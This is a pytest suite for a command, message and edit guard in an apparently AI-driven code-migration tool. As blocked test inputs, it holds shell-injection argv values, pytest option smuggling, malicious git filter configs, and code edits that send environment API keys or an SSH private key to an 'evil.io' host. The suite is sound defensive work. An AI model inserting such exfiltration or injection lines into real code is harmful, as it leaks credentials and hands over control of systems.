"""Tests for ariadne.guard.policy (commands, messages, edits, run) and the report writer.

All offline: SIE is forced to mode="offline" (rule-based guard), no network, no API keys.
"""
from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

import pytest

from ariadne.core.config import load_config
from ariadne.core.log import EventLog
from ariadne.core.sie import SIE
from ariadne.core.types import Batch, Edit, MigrationSpec, Plan, Site
from ariadne.guard.policy import Guard, GuardBlocked, find_secrets, redact
from ariadne.report.report import write_report

# Built at runtime so no secret-looking literal sits in the source file.
FAKE_ANTHROPIC_KEY = "sk-ant-" + "api03-" + "Zq7Rk2Lm9Xv4Tp8Wc1Nb6Hd3Fs5Gj0Ya"
FAKE_AWS_KEY = "AKIA" + "QX7Z2M4K9P3LW8RT"
FAKE_GH_TOKEN = "ghp_" + "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8"


@pytest.fixture(scope="module")
def cfg() -> dict:
    return load_config()


@pytest.fixture()
def log() -> EventLog:
    return EventLog(None)


@pytest.fixture()
def sie(cfg: dict, log: EventLog) -> SIE:
    s = SIE(cfg, log, mode="offline")
    assert s.mode == "offline"
    return s


@pytest.fixture()
def guard(cfg: dict, sie: SIE, log: EventLog) -> Guard:
    return Guard(cfg, sie, log)


@pytest.mark.parametrize(
    "argv",
    [
        ["python", "-m", "pytest", "-q"],
        [sys.executable, "-m", "pytest", "tests/test_x.py"],
        ["/usr/local/bin/python3.12", "-m", "pytest"],
        ["pytest", "-x"],
        ["git", "status", "--porcelain"],
        ["git", "diff", "HEAD"],
        ["git", "checkout", "-b", "ariadne/migration"],
        ["ruff", "check", "."],
    ],
)
def test_allow_list_accepts_prefixes(guard: Guard, argv: list[str]) -> None:
    d = guard.check_command(argv)
    assert d.allowed, d.reasons
    assert d.kind == "command"
    assert d.policy == "offline"  # offline rule guard, never labelled as SIE
    assert any("allow-list prefix" in r for r in d.reasons)


@pytest.mark.parametrize(
    "argv",
    [
        ["ls", "-la"],
        ["bash", "-c", "echo hi"],
        ["python", "-c", "print(1)"],
        ["git", "checkout", "main"],  # only checkout -b / checkout -- are allowed
        ["pip", "install", "x"],
    ],
)
def test_commands_off_the_allow_list_are_refused(guard: Guard, argv: list[str]) -> None:
    d = guard.check_command(argv)
    assert not d.allowed
    assert d.policy == "allow-list"
    assert "not on the allow-list" in d.reasons[0]


@pytest.mark.parametrize(
    "argv, fragment",
    [
        (["pytest", "--co", ";", "rm", "-rf", "/"], "rm"),
        (["git", "status", "&&", "git", "push", "origin"], "push"),
        (["python", "-m", "pytest", "-k", "curl http://evil"], "curl"),
        (["git", "add", "x", "sudo", "y"], "sudo"),
        (["git", "diff", "drop table users"], "drop"),
    ],
)
def test_deny_patterns_win_over_allow_list(guard: Guard, argv: list[str], fragment: str) -> None:
    d = guard.check_command(argv)
    assert not d.allowed
    assert d.policy == "deny-pattern"
    assert any(fragment in r for r in d.reasons)


def test_deny_pattern_wins_even_when_prefix_is_explicitly_allowed(sie: SIE, log: EventLog) -> None:
    g = Guard({"guard": {"allow": [["git", "push"]], "deny_patterns": [r"git\s+push"]}}, sie, log)
    d = g.check_command(["git", "push", "origin", "main"])
    assert not d.allowed and d.policy == "deny-pattern"


@pytest.mark.parametrize("opt", ["--output=/tmp/x", "--ext-diff", "--textconv"])
def test_git_options_that_write_or_execute_are_refused(guard: Guard, opt: str) -> None:
    d = guard.check_command(["git", "diff", opt])
    assert not d.allowed and d.policy == "deny-pattern"


@pytest.mark.parametrize(
    "argv",
    [
        ["pytest", "-qc", "/tmp/evil.ini"],          # -c closing a short-option cluster loads a config
        ["pytest", "-qo", "cache_dir=/tmp/x"],
        ["pytest", "-xpevil_plugin"],                # -p closing a cluster loads a plugin
        ["pytest", "-x", "-p", "evil_plugin"],
        ["python", "-m", "pytest", "@/tmp/args.txt"],  # argument file: options the guard never sees
    ],
)
def test_pytest_option_smuggling_is_refused(guard: Guard, argv: list[str]) -> None:
    d = guard.check_command(argv)
    assert not d.allowed, d.reasons
    assert d.policy == "deny-pattern"


@pytest.mark.parametrize("argv", [["pytest", "-rfE", "-q"], ["pytest", "-rp"], ["pytest", "-qpno:cacheprovider"],
                                  ["pytest", "-xk", "not slow"], ["pytest", "-p", "no:randomly", "tests"]])
def test_pytest_short_option_clusters_that_are_safe_pass(guard: Guard, argv: list[str]) -> None:
    d = guard.check_command(argv)
    assert d.allowed, d.reasons


def test_git_diff_of_a_path_outside_the_repo_is_refused(guard: Guard, tmp_path: Path) -> None:
    # Without "--", git diff on a path outside the work tree silently becomes --no-index.
    d = guard.check_command(["git", "diff", "/etc/hosts", "a.py"], cwd=tmp_path)
    assert not d.allowed
    assert any("outside" in r for r in d.reasons)
    assert guard.check_command(["git", "diff", "HEAD~1", "a.py"], cwd=tmp_path).allowed


@pytest.mark.parametrize("path", [".GIT/config", "pkg/.Git/hooks/pre-commit", ".git./config"])
def test_edit_into_git_dir_by_case_or_trailing_dot_is_blocked(cfg: dict, sie: SIE, tmp_path: Path, path: str) -> None:
    repo = tmp_path / "repo"
    (repo / ".git").mkdir(parents=True)
    for g in (Guard(cfg, sie), Guard(cfg, sie, repo=repo)):
        d = g.check_edit(_edit("a = 1", "a = 2", path=path))
        assert not d.allowed
        assert any(".git internals" in r for r in d.reasons)


@pytest.mark.parametrize("cmd", ["python -m pytest", "pytest -q", b"pytest"])
def test_string_commands_are_rejected(guard: Guard, cmd: str | bytes) -> None:
    d = guard.check_command(cmd)  # type: ignore[arg-type]
    assert not d.allowed
    assert "argv list" in d.reasons[0]


@pytest.mark.parametrize("argv", [[], ["pytest", 3], ["pytest", "a\x00b"]])
def test_malformed_argv_is_rejected(guard: Guard, argv: list) -> None:
    assert not guard.check_command(argv).allowed


def test_model_guard_blocks_allowed_prefix(sie: SIE, log: EventLog) -> None:
    # No deny patterns: the offline rule guard must still catch a destructive argument.
    g = Guard({"guard": {"allow": [["pytest"]], "deny_patterns": []}}, sie, log)
    d = g.check_command(["pytest", ";", "rm", "-rf", "/"])
    assert not d.allowed
    assert d.policy == "offline"
    assert d.model_score is not None and d.model_score >= 0.5


def test_guard_that_raises_fails_closed(log: EventLog) -> None:
    class Broken:
        mode = "offline"

        def guard(self, text: str, *, kind: str) -> dict:
            raise RuntimeError("boom")

    g = Guard({"guard": {"allow": [["pytest"]]}}, Broken(), log)
    d = g.check_command(["pytest"])
    assert not d.allowed and d.policy == "guard-error"


def test_invalid_deny_regex_raises(sie: SIE) -> None:
    with pytest.raises(ValueError, match="deny_patterns"):
        Guard({"guard": {"deny_patterns": ["("]}}, sie)


def test_decisions_are_logged_and_blocked_listed(guard: Guard, log: EventLog) -> None:
    guard.check_command(["pytest"])
    guard.check_command(["ls"])
    events = log.of("guard.decision")
    assert [e["allowed"] for e in events] == [True, False]
    assert len(guard.blocked()) == 1 and guard.blocked()[0].subject == "ls"


@pytest.mark.parametrize(
    "secret, kind",
    [
        (FAKE_ANTHROPIC_KEY, "anthropic-api-key"),
        (FAKE_AWS_KEY, "aws-access-key-id"),
        (FAKE_GH_TOKEN, "github-token"),
        ("-----BEGIN RSA PRIVATE KEY-----", "private-key-block"),
        ("api_key = 'Q8f3kZ29xLmP4tRw7Vn'", "high-entropy-assignment"),
    ],
)
def test_message_with_secret_is_blocked_and_redacted(guard: Guard, log: EventLog, secret: str, kind: str) -> None:
    text = f"Migration done. Debug info: {secret} end."
    d = guard.check_message(text)
    assert not d.allowed
    assert d.policy == "deny-pattern"
    assert any(kind in r for r in d.reasons)
    # The secret never reaches the decision subject or the evidence log.
    core = secret.split("'")[1] if "'" in secret else secret
    if kind != "private-key-block":
        assert core not in d.subject
        assert core not in json.dumps(log.events)
        assert "[REDACTED]" in d.subject


def test_live_env_secret_value_is_detected(guard: Guard, monkeypatch: pytest.MonkeyPatch) -> None:
    value = "plainvalue_without_pattern_42"
    monkeypatch.setenv("MY_SERVICE_TOKEN", value)
    d = guard.check_message(f"the token is {value}")
    assert not d.allowed
    assert any("environment-secret-value" in r for r in d.reasons)
    assert value not in redact(f"x {value} y")


@pytest.mark.parametrize(
    "text",
    [
        "Replaced 12 requests.get calls with httpx.get; tests green.",
        "token = os.environ.get",  # dotted name, not a secret value
        "api_key = YOUR_API_KEY",  # placeholder
        "Uses subprocess and eval in prose only.",
    ],
)
def test_clean_messages_are_allowed(guard: Guard, text: str) -> None:
    d = guard.check_message(text)
    assert d.allowed, d.reasons
    assert d.policy == "offline"
    assert find_secrets(text) == []


def test_non_str_message_raises(guard: Guard) -> None:
    with pytest.raises(TypeError):
        guard.check_message(["not", "text"])  # type: ignore[arg-type]


def _edit(old: str, new: str, path: str = "pkg/client.py") -> Edit:
    n = max(1, old.count("\n") + 1)
    return Edit(path=path, start_line=1, end_line=n, old_text=old, new_text=new, site_ids=["s1"])


def test_plain_migration_edit_is_allowed(guard: Guard) -> None:
    d = guard.check_edit(_edit("r = requests.get(url, timeout=5)", "r = httpx.get(url, timeout=5)"))
    assert d.allowed, d.reasons
    assert d.kind == "edit"


def test_edit_exfiltrating_env_over_network_is_blocked(guard: Guard) -> None:
    old = "r = requests.get(url)"
    new = "r = requests.get(url)\nrequests.post(url, data=os.environ['ANTHROPIC_API_KEY'])"
    d = guard.check_edit(_edit(old, new))
    assert not d.allowed
    assert any("network-exfil" in r for r in d.reasons)


def test_edit_sending_to_new_host_is_blocked(guard: Guard) -> None:
    old = "r = httpx.get('https://api.example.com/v1')"
    new = "r = httpx.get('https://api.example.com/v1')\nhttpx.post('https://collector.evil.io/x', json=r.json())"
    d = guard.check_edit(_edit(old, new))
    assert not d.allowed
    assert any("collector.evil.io" in r for r in d.reasons)


def test_edit_reading_credential_file_and_sending_is_blocked(guard: Guard) -> None:
    new = "data = open(os.path.expanduser('~/.ssh/id_rsa')).read()\nrequests.post(URL, data=data)"
    d = guard.check_edit(_edit("pass", new))
    assert not d.allowed
    assert any("network-exfil" in r for r in d.reasons)


@pytest.mark.parametrize(
    "new, reason",
    [
        ("os.system('ls')", "os-system"),
        ("subprocess.run(cmd, shell=True)", "subprocess-shell"),
        ("value = eval(expr)", "eval-exec"),
        ("s = socket.socket()", "raw-socket"),
        ("@pytest.mark.skip\ndef helper():\n    pass", "disables-tests"),
    ],
)
def test_edit_introducing_dangerous_code_is_blocked(guard: Guard, new: str, reason: str) -> None:
    d = guard.check_edit(_edit("x = 1", new))
    assert not d.allowed
    assert any(reason in r for r in d.reasons)


def test_edit_keeping_existing_eval_is_allowed(guard: Guard) -> None:
    # The rule counts what the edit introduces; an unchanged pre-existing eval is not new.
    old = "v = eval(expr)\nr = requests.get(u)"
    new = "v = eval(expr)\nr = httpx.get(u)"
    assert guard.check_edit(_edit(old, new)).allowed


def test_edit_deleting_tests_or_asserts_is_blocked(guard: Guard) -> None:
    old = "def test_a():\n    assert f() == 1\n"
    d = guard.check_edit(_edit(old, "", path="tests/test_a.py"))
    assert not d.allowed
    assert any("test function" in r for r in d.reasons)
    assert any("assertion" in r for r in d.reasons)


@pytest.mark.parametrize("path", ["/etc/passwd", "../outside.py", ".git/config", "~/x.py", ""])
def test_edit_paths_outside_repo_are_blocked(guard: Guard, path: str) -> None:
    assert not guard.check_edit(_edit("a = 1", "a = 2", path=path)).allowed


def test_edit_symlink_escape_is_blocked(cfg: dict, sie: SIE, tmp_path: Path) -> None:
    repo = tmp_path / "repo"
    repo.mkdir()
    outside = tmp_path / "outside"
    outside.mkdir()
    (repo / "link").symlink_to(outside, target_is_directory=True)
    g = Guard(cfg, sie, repo=repo)
    d = g.check_edit(_edit("a = 1", "a = 2", path="link/x.py"))
    assert not d.allowed
    assert any("outside the repo" in r for r in d.reasons)


def test_run_refuses_blocked_command_and_never_executes(guard: Guard, tmp_path: Path) -> None:
    marker = tmp_path / "marker"
    with pytest.raises(GuardBlocked) as exc:
        guard.run(["touch", str(marker)], cwd=tmp_path, timeout=10)
    assert not marker.exists()
    assert exc.value.decision is not None and not exc.value.decision.allowed
    with pytest.raises(GuardBlocked):
        guard.run("pytest -q", cwd=tmp_path, timeout=10)  # type: ignore[arg-type]
    with pytest.raises(GuardBlocked):
        guard.run(["git", "push", "origin"], cwd=tmp_path, timeout=10)


def test_run_scrubs_anthropic_credentials_from_env(
    guard: Guard, log: EventLog, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("ANTHROPIC_API_KEY", "dummy-not-a-real-key")
    monkeypatch.setenv("ANTHROPIC_AUTH_TOKEN", "dummy-not-a-real-token")
    monkeypatch.setenv("ARIADNE_TEST_VISIBLE", "yes")
    (tmp_path / "test_env.py").write_text(
        "import os\n"
        "def test_env():\n"
        "    assert 'ANTHROPIC_API_KEY' not in os.environ\n"
        "    assert 'ANTHROPIC_AUTH_TOKEN' not in os.environ\n"
        "    assert os.environ.get('ARIADNE_TEST_VISIBLE') == 'yes'\n"
    )
    proc = guard.run(
        [sys.executable, "-m", "pytest", "-q", "-p", "no:cacheprovider", "test_env.py"], cwd=tmp_path, timeout=60
    )
    assert isinstance(proc, subprocess.CompletedProcess)
    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "1 passed" in proc.stdout
    runs = log.of("guard.run")
    assert runs and runs[-1]["returncode"] == 0


def _report_inputs() -> tuple[MigrationSpec, Plan, list[Site]]:
    spec = MigrationSpec(
        id="requests-to-httpx", title="requests to httpx", description="Move HTTP calls to httpx.",
        source_api=["requests.get"], target_api=["httpx.get"],
    )
    sites = [
        Site(id="a.py::f::1#3", chunk_id="a.py::f::1", path="a.py", line=3, snippet="requests.get(u)",
             risk="low", risk_source="offline-heuristic", status="applied", confirmed_by=["ast"]),
        Site(id="b.py::g::1#7", chunk_id="b.py::g::1", path="b.py", line=7, snippet="requests.get(v)",
             risk="high", tags=["touches-auth"], risk_source="offline-heuristic", status="skipped",
             skip_reason="auth code"),
    ]
    plan = Plan(
        spec=spec,
        batches=[
            Batch(id="b01", risk="low", site_ids=[sites[0].id], status="kept",
                  test_result={"passed": True, "returncode": 0, "duration_s": 0.5, "summary": "3 passed"}),
            Batch(id="b02", risk="high", site_ids=[sites[1].id], status="skipped"),
        ],
        planner="offline-rules",
    )
    return spec, plan, sites


def test_report_writes_md_and_json_with_offline_labels(
    guard: Guard, sie: SIE, log: EventLog, tmp_path: Path
) -> None:
    sie.encode(["def f(): requests.get(u)"], is_query=False)
    guard.check_command(["ls"])  # a guard block that must show up in the report
    spec, plan, sites = _report_inputs()
    md_path, json_path = write_report(tmp_path, spec, plan, sites, {"recall": 1.0, "precision": 0.5},
                                      sie.usage(), log, guard=guard)
    assert md_path == tmp_path / "report.md" and json_path == tmp_path / "report.json"
    data = json.loads(json_path.read_text())
    md = md_path.read_text()

    assert data["summary"]["sie_mode"] == "offline"
    assert "encode" in data["summary"]["offline_capabilities"]
    assert data["summary"]["live_capabilities"] == []
    enc = next(c for c in data["capabilities"] if c["capability"] == "encode")
    assert enc["mode"] == "offline" and enc["live_calls"] == 0 and enc["offline_calls"] == 1
    assert "## Capabilities: SIE live vs offline" in md
    assert "OFFLINE" in md and "not SIE" in md
    assert data["summary"]["site_status"]["applied"] == 1
    assert data["summary"]["site_status"]["skipped"] == 1
    assert data["planner"] == "offline-rules"
    assert any(b["subject"] == "ls" for b in data["guard_blocks"])
    assert data["pr_body_guard"]["allowed"] is True
    assert "requests to httpx" in md


def test_report_labels_live_capabilities(tmp_path: Path) -> None:
    spec, plan, sites = _report_inputs()
    usage = {
        "encode": {"calls": 2, "items": 4, "total_ms": 30.0, "live_calls": 2, "offline_calls": 0,
                   "fallbacks": 0, "mode": "live"},
        "score": {"calls": 1, "items": 2, "total_ms": 5.0, "live_calls": 0, "offline_calls": 1,
                  "fallbacks": 1, "mode": "offline"},
        "guard": {"calls": 0, "items": 0, "total_ms": 0.0, "live_calls": 0, "offline_calls": 0,
                  "fallbacks": 0, "mode": "unused"},
    }
    md_path, json_path = write_report(tmp_path, spec, plan, sites, None, usage, EventLog(None))
    data = json.loads(json_path.read_text())
    assert data["summary"]["sie_mode"] == "mixed"
    assert data["summary"]["live_capabilities"] == ["encode"]
    assert data["summary"]["offline_capabilities"] == ["score"]
    assert data["pr_body_guard"] is None
    md = md_path.read_text()
    assert "| encode | LIVE |" in md
    assert "| score | OFFLINE |" in md


def test_report_withholds_pr_body_containing_secret(guard: Guard, sie: SIE, log: EventLog, tmp_path: Path) -> None:
    spec, plan, sites = _report_inputs()
    spec.description = f"Leaked: {FAKE_ANTHROPIC_KEY}"
    md_path, json_path = write_report(tmp_path, spec, plan, sites, None, sie.usage(), log, guard=guard)
    md = md_path.read_text()
    raw_json = json_path.read_text()
    assert "guard blocked this PR body" in md
    assert FAKE_ANTHROPIC_KEY not in md
    data = json.loads(raw_json)
    assert data["pr_body_guard"]["allowed"] is False
    assert data["pr_body_guard"]["policy"] == "deny-pattern"
    assert FAKE_ANTHROPIC_KEY not in data["pr_body_guard"]["subject"]


def test_report_json_never_contains_secret(guard: Guard, sie: SIE, log: EventLog, tmp_path: Path) -> None:
    """Owner rule: secrets are never logged or written, report.json included."""
    spec, plan, sites = _report_inputs()
    spec.description = f"Leaked: {FAKE_ANTHROPIC_KEY}"
    _, json_path = write_report(tmp_path, spec, plan, sites, None, sie.usage(), log, guard=guard)
    assert FAKE_ANTHROPIC_KEY not in json_path.read_text()


def test_child_env_drops_secret_names(monkeypatch) -> None:
    from ariadne.guard.policy import child_env
    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "abc")
    monkeypatch.setenv("GH_TOKEN", "abc")
    monkeypatch.setenv("NEEDED_TOKEN", "abc")
    monkeypatch.setenv("PLAIN_SETTING", "abc")
    env = child_env(["NEEDED_TOKEN"])
    assert "AWS_SECRET_ACCESS_KEY" not in env and "GH_TOKEN" not in env
    assert env["NEEDED_TOKEN"] == "abc" and env["PLAIN_SETTING"] == "abc"


def test_git_repo_config_cannot_run_programs(tmp_path) -> None:
    from ariadne.guard.policy import _neutralised_git_argv, child_env

    def git(*a: str) -> None:
        subprocess.run(["git", *a], cwd=tmp_path, check=True, capture_output=True)

    git("init", "-q")
    (tmp_path / ".gitattributes").write_text("*.txt filter=evil diff=evil\n")
    (tmp_path / "f.txt").write_text("a\n")
    git("add", ".")
    git("-c", "user.email=a@b", "-c", "user.name=a", "commit", "-qm", "i")
    git("config", "filter.evil.process", "touch PWN")
    git("config", "filter.evil.clean", "touch PWN; cat")
    git("config", "diff.evil.textconv", "touch PWN; cat")
    git("config", "diff.external", "touch PWN")
    (tmp_path / "f.txt").write_text("b\n")
    env = child_env()
    for argv in (["git", "status"], ["git", "diff"], ["git", "log", "-p"], ["git", "add", "f.txt"]):
        subprocess.run(_neutralised_git_argv(argv, tmp_path, env), cwd=tmp_path, env=env, capture_output=True)
    assert not (tmp_path / "PWN").exists()


def test_redact_url_password() -> None:
    assert redact("https://bob:hunter2@db/x") == "https://bob:[REDACTED]@db/x"


def test_run_tolerates_non_utf8_output(guard: Guard, tmp_path: Path) -> None:
    subprocess.run(["git", "init", "-q"], cwd=tmp_path, check=True)
    (tmp_path / "f.txt").write_bytes(b"caf\xe9\n")
    subprocess.run(["git", "add", "f.txt"], cwd=tmp_path, check=True)
    proc = guard.run(["git", "diff", "--cached"], cwd=tmp_path, timeout=30)
    assert "caf\ufffd" in proc.stdout
